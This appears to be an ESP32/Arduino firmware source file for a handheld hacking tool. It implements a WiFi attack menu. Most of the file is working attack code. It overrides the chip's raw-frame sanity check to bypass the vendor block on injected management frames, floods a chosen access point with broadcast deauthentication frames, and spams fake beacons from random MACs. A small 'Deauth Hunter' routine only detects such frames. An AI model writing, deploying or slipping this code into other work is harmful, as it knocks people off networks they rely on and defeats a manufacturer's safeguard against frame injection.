#include <Arduino.h>
#include "globals.h"
#include "wifi_atks.h"
#include "display.h"
#include "mykeyboard.h"
#include "wifi_common.h"
#include <esp_wifi.h>

extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
    if (arg == 31337) return 1;
    return 0;
}

uint8_t deauth_frame[26] = {
    0xc0, 0x00, 0x3a, 0x01,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0xf0, 0xff, 0x02, 0x00
};

// ============ DEAUTH ATTACK ============
void deauth_attack() {
    WiFi.mode(WIFI_MODE_STA);
    int nets = WiFi.scanNetworks();
    options.clear();
    for (int i = 0; i < nets && i < 20; i++) {
        String ssid = WiFi.SSID(i);
        String bssid = WiFi.BSSIDstr(i);
        int ch = WiFi.channel(i);
        options.push_back({ ssid.c_str(), [=]() {
            uint8_t ap_mac[6];
            sscanf(bssid.c_str(), "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
                   &ap_mac[0], &ap_mac[1], &ap_mac[2],
                   &ap_mac[3], &ap_mac[4], &ap_mac[5]);
            
            WiFi.mode(WIFI_AP);
            esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
            memcpy(&deauth_frame[10], ap_mac, 6);
            memcpy(&deauth_frame[16], ap_mac, 6);
            
            int packets = 0, lastPackets = 0;
            unsigned long start = millis(), lastFPS = start;
            
            while (!checkPrevPress()) {
                for (int k = 0; k < 3; k++) {
                    esp_wifi_80211_tx(WIFI_IF_AP, deauth_frame, 26, false);
                    packets++;
                }
                if (millis() - lastFPS >= 1000) {
                    int fps = packets - lastPackets;
                    drawMainBorder();
                    tft.setCursor(12, 30);
                    tft.setTextColor(FGCOLOR);
                    tft.printf("Target: %s", ssid.c_str());
                    tft.setCursor(12, 50);
                    tft.printf("Channel: %d", ch);
                    tft.setCursor(12, 70);
                    tft.printf("Packets: %d", packets);
                    tft.setCursor(12, 90);
                    tft.printf("FPS: %d", fps);
                    lastPackets = packets;
                    lastFPS = millis();
                }
                delay(1);
            }
            WiFi.mode(WIFI_OFF);
            backToMenu();
        }});
    }
    options.push_back({"Main Menu", [=]() { backToMenu(); }});
    loopOptions(options);
    WiFi.mode(WIFI_OFF);
}

// ============ BEACON SPAM ============
uint8_t beaconPacket[109] = {
  0x80, 0x00, 0x00, 0x00, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
  0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06,
  0x00, 0x00, 0x83, 0x51, 0xf7, 0x8f, 0x0f, 0x00, 0x00, 0x00,
  0xe8, 0x03, 0x31, 0x00, 0x00, 0x20,
  0x20,0x20,0x20,0x20,0x20,0x20,0x20,0x20,
  0x20,0x20,0x20,0x20,0x20,0x20,0x20,0x20,
  0x20,0x20,0x20,0x20,0x20,0x20,0x20,0x20,
  0x20,0x20,0x20,0x20,0x20,0x20,0x20,0x20,
  0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c,
  0x03, 0x01, 0x01, 0x30, 0x18,
  0x01, 0x00, 0x00, 0x0f, 0xac, 0x02,
  0x02, 0x00, 0x00, 0x0f, 0xac, 0x04, 0x00, 0x0f, 0xac, 0x04,
  0x01, 0x00, 0x00, 0x0f, 0xac, 0x02,
  0x00, 0x00
};

const char Beacons[] PROGMEM = {
  "Mom Use This One\nAbraham Linksys\nBenjamin FrankLAN\nMartin Router King\n"
  "Pretty Fly for a Wi-Fi\nBill Wi the Science Fi\nI Believe Wi Can Fi\n"
  "Tell My Wi-Fi Love Her\nNo More Mister Wi-Fi\nLAN Solo\n"
  "The LAN Before Time\nSilence of the LANs\nHouse LANister\n"
  "Winternet Is Coming\nPing's Landing\nThe Ping in the North\n"
  "This LAN Is My LAN\nGet Off My LAN\nThe Promised LAN\n"
  "The LAN Down Under\nFBI Surveillance Van 4\nArea 51 Test Site\n"
  "Drive-By Wi-Fi\nPlanet Express\nWu Tang LAN\nDarude LANstorm\n"
  "Never Gonna Give You Up\nHide Yo Kids, Hide Yo Wi-Fi\nLoading…\n"
  "Searching…\nVIRUS.EXE\nFree Public Wi-Fi\nNo Free Wi-Fi Here\n"
  "It Hurts When IP\nDora the Internet Explorer\n404 Wi-Fi Unavailable\n"
  "Porque-Fi\nTitanic Syncing\nTest Wi-Fi Please Ignore\n"
  "Drop It Like It's Hotspot\nLife in the Fast LAN\n"
  "The Creep Next Door\nYe Olde Internet\n"
};

void beaconAttack() {
    WiFi.mode(WIFI_MODE_STA);
    randomSeed(millis());
    int BeaconMode = 0;
    options = {
        {"Funny SSID", [&]() { BeaconMode = 0; }},
        {"Random",     [&]() { BeaconMode = 1; }},
        {"Main Menu",  [=]() { backToMenu(); }}
    };
    delay(200);
    loopOptions(options);
    
    wifiConnected = true;
    drawMainBorder();
    tft.setCursor(12, 30);
    tft.setTextColor(FGCOLOR);
    tft.print("Beacon Spam");
    
    while (!checkPrevPress()) {
        uint8_t mac[6];
        for(int i=0;i<6;i++) mac[i]=random(256);
        memcpy(&beaconPacket[10], mac, 6);
        memcpy(&beaconPacket[16], mac, 6);
        
        char ssid[33] = "                                ";
        if(BeaconMode == 0) {
            static int idx = 0;
            // Skip to the idx-th line, but stop at the end of the string so a
            // stale/too-large idx can never read past the Beacons buffer.
            const char* p = Beacons;
            for(int k=0; k<idx && *p; k++) {
                while(*p && *p != '\n') p++;
                if(*p == '\n') p++;
            }
            if(!*p) { idx = 0; p = Beacons; }   // wrapped past the last name: restart
            int len = 0;
            while(p[len] && p[len] != '\n' && len < 32) len++;
            memcpy(ssid, p, len);
            idx++;
        } else {
            const char* charset = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ";
            int len = random(7, 23);
            for(int i=0;i<len;i++) ssid[i] = charset[random(strlen(charset))];
        }
        memcpy(&beaconPacket[38], ssid, 32);
        for(int k=0;k<20;k++) {
            esp_wifi_80211_tx(WIFI_IF_STA, beaconPacket, sizeof(beaconPacket), 0);
        }
        delay(10);
    }
    wifiDisconnect();
}

// ============ DEAUTH HUNTER ============
struct DeauthStats { uint32_t total = 0, unique = 0, last = 0; };
DeauthStats dh_stats;
std::vector<String> dh_macs;
bool dh_active = false;

void dh_callback(void* buf, wifi_promiscuous_pkt_type_t type) {
    if (!dh_active || type != WIFI_PKT_MGMT) return;
    wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
    uint8_t* frame = pkt->payload;
    if (frame[0] == 0xC0 || frame[0] == 0xA0) {
        dh_stats.total++;
        char mac[18];
        snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X",
                 frame[10], frame[11], frame[12], frame[13], frame[14], frame[15]);
        bool found = false;
        for (auto& m : dh_macs) if (m == mac) { found = true; break; }
        if (!found) { dh_macs.push_back(mac); dh_stats.unique++; }
    }
}

void deauth_hunter() {
    WiFi.mode(WIFI_MODE_STA);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(dh_callback);
    dh_stats.total = 0; dh_stats.unique = 0; dh_stats.last = millis();
    dh_macs.clear();
    dh_active = true;
    uint8_t ch = 1;
    while (!checkPrevPress()) {
        if (millis() - dh_stats.last > 500) {
            ch++;
            if (ch > 13) ch = 1;
            esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
            dh_stats.last = millis();
        }
        static unsigned long last_draw = 0;
        if (millis() - last_draw > 1000) {
            drawMainBorder();
            tft.setCursor(12, 30);
            tft.printf("Packets: %d", dh_stats.total);
            tft.setCursor(12, 50);
            tft.printf("APs: %d", dh_stats.unique);
            tft.setCursor(12, 70);
            tft.printf("Ch: %d", ch);
            last_draw = millis();
        }
        delay(50);
    }
    dh_active = false;
    esp_wifi_set_promiscuous(false);
    WiFi.mode(WIFI_OFF);
}

void wifi_atk_menu() {
    options = {
        {"Deauth Attack", [=]() { deauth_attack(); }},
        {"Deauth Hunter", [=]() { deauth_hunter(); }},
        {"Beacon SPAM",   [=]() { beaconAttack(); }},
        {"Main Menu",     [=]() { backToMenu(); }}
    };
    delay(200);
    loopOptions(options);
}
